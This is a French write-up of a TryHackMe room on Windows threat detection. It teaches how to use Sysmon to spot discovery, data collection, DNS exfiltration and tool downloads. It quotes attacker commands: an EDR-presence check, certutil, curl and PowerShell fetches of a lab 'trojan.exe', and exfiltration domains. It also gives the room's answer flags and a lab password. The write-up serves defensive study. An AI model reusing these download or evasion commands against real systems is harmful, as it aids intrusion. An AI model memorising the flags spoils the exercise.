# Windows Threat Detection 2 — Windows Security Monitoring (TryHackMe)

**Catégorie :** Blue Team / SOC / Windows Security Monitoring  
**Date de complétion :** 08/12/2026  
**Lien :** https://tryhackme.com/room/windowsthreatdetection2  
**Parcours :** [SOC Level 1](https://tryhackme.com/path/outline/soclevel1)

---

## 🎯 Objectif de la room

Cette room poursuit le parcours après l'accès initial : une fois l'attaquant sur la machine, que fait-il, et comment le détecter ? Elle couvre quatre phases séquentielles de la kill chain — **Discovery** (reconnaissance de l'hôte), **Collection** (recherche de données sensibles), **Exfiltration** (envoi vers l'extérieur) et **Ingress Tool Transfer** (téléchargement d'outils supplémentaires). L'objectif est de savoir **reconstruire une chaîne d'attaque** à partir de Sysmon et des journaux Windows, en corrélant processus, fichiers, presse-papiers et requêtes DNS.

---

## 🧠 Ce que j'ai appris

### Mapping MITRE ATT&CK

Les activités couvertes correspondent aux tactiques suivantes [citation:2] :
- **Discovery** (TA0007) — comprendre l'environnement avant d'agir.
- **Collection** (TA0009) / **Credential Access** (TA0006) — rassembler les données d'intérêt.
- **Exfiltration** (TA0010) — envoyer les données à l'extérieur.
- **Ingress Tool Transfer** (T1105) — télécharger des outils supplémentaires.

### Discovery : cartographier la cible

Une fois l'accès obtenu, l'attaquant cherche à savoir **où il est** : privilèges, réseau, produits de sécurité actifs. Les commandes typiques incluent `whoami`, `net user`, `tasklist`, `ipconfig`, `systeminfo` [citation:2].

**Détection dans Sysmon Event ID 1 (Process Creation)** : le signal n'est pas une commande isolée (qui peut être légitime), mais une **séquence rapide** de commandes de reconnaissance lancées par un **parent inhabituel** (comme `invoice.pdf.exe` plutôt que `cmd.exe` ou `explorer.exe`) [citation:2].

**Scénario de la room** — le sample `invoice.pdf.exe` exécute :
1. **`whoami`** en premier — identification de l'utilisateur courant [citation:1][citation:3][citation:4].
2. Puis une vérification de la présence de l'EDR Defender via **`cmd /c "tasklist /v | findstr MsSense.exe || echo No MS Defender EDR"`** [citation:1][citation:3].
3. Enfin, une requête DNS vers **`exfil.beecz.cafe`** (Sysmon Event ID 22) pour envoyer les découvertes [citation:1][citation:3][citation:4].

**Point clé** : la détection repose sur la **corrélation parent-enfant** et sur la **séquence temporelle**, pas sur une signature statique.

### Collection : ce que l'attaquant cherche

La phase de Collection cible les données à forte valeur : mots de passe, clés SSH, documents sensibles. La room illustre cela avec des artefacts concrets laissés sur la VM :

| Artefact | Emplacement | Leçon défensive |
|---|---|---|
| Mot de passe Facebook sauvegardé | Chrome Password Manager | Les navigateurs stockent des secrets accessibles à tout processus utilisateur [citation:1][citation:3] |
| Clé SSH privée | `C:\Users\Administrator\.ssh\thm-access-database.key` | Les clés privées sont des cibles prioritaires [citation:1][citation:8] |
| PDF sensible | `thm-network-diagram-2025.pdf` | La reconnaissance documentaire précède souvent l'exfiltration [citation:3][citation:8] |

**Détection dans Sysmon** :
- **Event ID 1** — le stealer crée le répertoire de staging **`staging_58f1`** [citation:1][citation:4].
- Les commandes de copie ciblent trois extensions : **`docx`, `pdf`, `xlsx`** [citation:1][citation:3].
- **`Get-ClipBoard`** est utilisé pour lire le presse-papiers — un indicateur fort de vol de secrets [citation:1][citation:3].
- **Event ID 22** — l'exfiltration cible **`collecteddata-storage-2025.s3.amazonaws.com`** [citation:1][citation:3].

### Ingress Tool Transfer : quatre méthodes, quatre signatures

La room compare quatre façons de télécharger un outil malveillant depuis `http://appsforfree.thm/trojan.exe`, chacune laissant une empreinte différente :

| Méthode | Commande | Flag | Signature défensive |
|---|---|---|---|
| **Navigateur** | Chrome → URL | `THM{just_use_web_browser}` | Trafic HTTP légitime, difficile à distinguer |
| **curl** | `curl.exe http://... -o good.exe` | `THM{curl_is_cool}` [citation:3][citation:8] | `curl.exe` lancé depuis `cmd.exe` — parent suspect |
| **certutil** | `certutil.exe -urlcache -f http://... notatrojan.exe` | `THM{abusing_certutil}` [citation:1][citation:3] | **LOLBin** classique : outil légitime détourné |
| **PowerShell IWR** | `powershell -c "iwr ... -OutFile ..."` | `THM{power_of_powershell}` [citation:3][citation:8] | Script Block Logging, CommandLine dans Sysmon |

**Leçon pour le SOC** : `certutil` et `curl` sont des **binaires signés Microsoft** ou présents par défaut — les signatures antivirus ne les bloquent pas. C'est le **contexte** (parent, ligne de commande, destination) qui révèle l'abus.

---

## 🛠️ Ce que j'ai manipulé

L'ensemble des exercices a été réalisé sur la **VM Windows** de la room, avec **Event Viewer** et **Sysmon Operational**.

- **Discovery** :
  - Exécution de `net user Administrator` → groupe **Administrators**.
  - Filtre Sysmon **Event ID 1** → `Image` du `net.exe` : **`C:\Windows\System32\net.exe`** [citation:1].
  - Lancement de `invoice.pdf.exe` → première commande enfant : **`whoami`**.
  - Recherche de la commande Defender : **`cmd /c "tasklist /v | findstr MsSense.exe || echo No MS Defender EDR"`**.
  - Filtre **Event ID 22** → domaine de découverte : **`exfil.beecz.cafe`**.
- **Collection** :
  - Inspection de Chrome Password Manager → mot de passe Facebook : **`nsAghv51BBav90!`** [citation:1].
  - Exploration de `C:\Users\Administrator\.ssh` → clé **`thm-access-database.key`**.
  - Filtre Sysmon **Event ID 1** → répertoire de staging : **`staging_58f1`**.
  - Extensions ciblées : **`docx, pdf, xlsx`**.
  - Cmdlet presse-papiers : **`Get-ClipBoard`**.
  - Filtre **Event ID 22** → exfiltration vers **`collecteddata-storage-2025.s3.amazonaws.com`**.
- **Ingress Tool Transfer** :
  - Chrome → flag `THM{just_use_web_browser}`.
  - `curl.exe` → flag `THM{curl_is_cool}`.
  - `certutil.exe -urlcache -f` → flag `THM{abusing_certutil}`.
  - `powershell -c "iwr ..."` → flag `THM{power_of_powershell}`.

---

## 📌 Ce que ça m'apporte pour un SOC

- **Détection par séquence, pas par signature** : je sais qu'une commande de discovery isolée (`whoami`) est bénigne — c'est la **rafale** de commandes depuis un **parent inhabituel** qui doit alerter. C'est le principe même de la détection comportementale.
- **Reconstruction de process tree** : je maîtrise la corrélation `ProcessId` / `ParentProcessId` dans Sysmon pour remonter du malware jusqu'à ses commandes enfants, et identifier **quelle action a été exécutée en premier**.
- **Lecture des indicateurs de Collection** : création de répertoire de staging, copie ciblée par extensions, appel à `Get-ClipBoard` — ces trois signaux ensemble sont une signature de **stealer**.
- **Exfiltration via DNS** : je sais que Sysmon Event ID 22 (DNS Query) permet de documenter une **tentative** d'exfiltration même si la résolution échoue — une preuve d'intention.
- **Abus de LOLBins** : `certutil` et `curl` sont des outils légitimes détournés. Je dois surveiller **qui les lance, avec quels arguments, vers quelle destination** — pas leur simple présence.
- **Valeur pour un employeur** : cette room démontre que je sais **investiguer une phase post-compromission** complète — discovery, collection, exfiltration, transfert d'outil — avec les journaux natifs du SOC. C'est exactement le type d'analyse attendu après une alerte EDR ou une suspicion de compromission sur un poste Windows.

---

## ✅ Statut

- [x] Room terminée
- [x] Write-up publié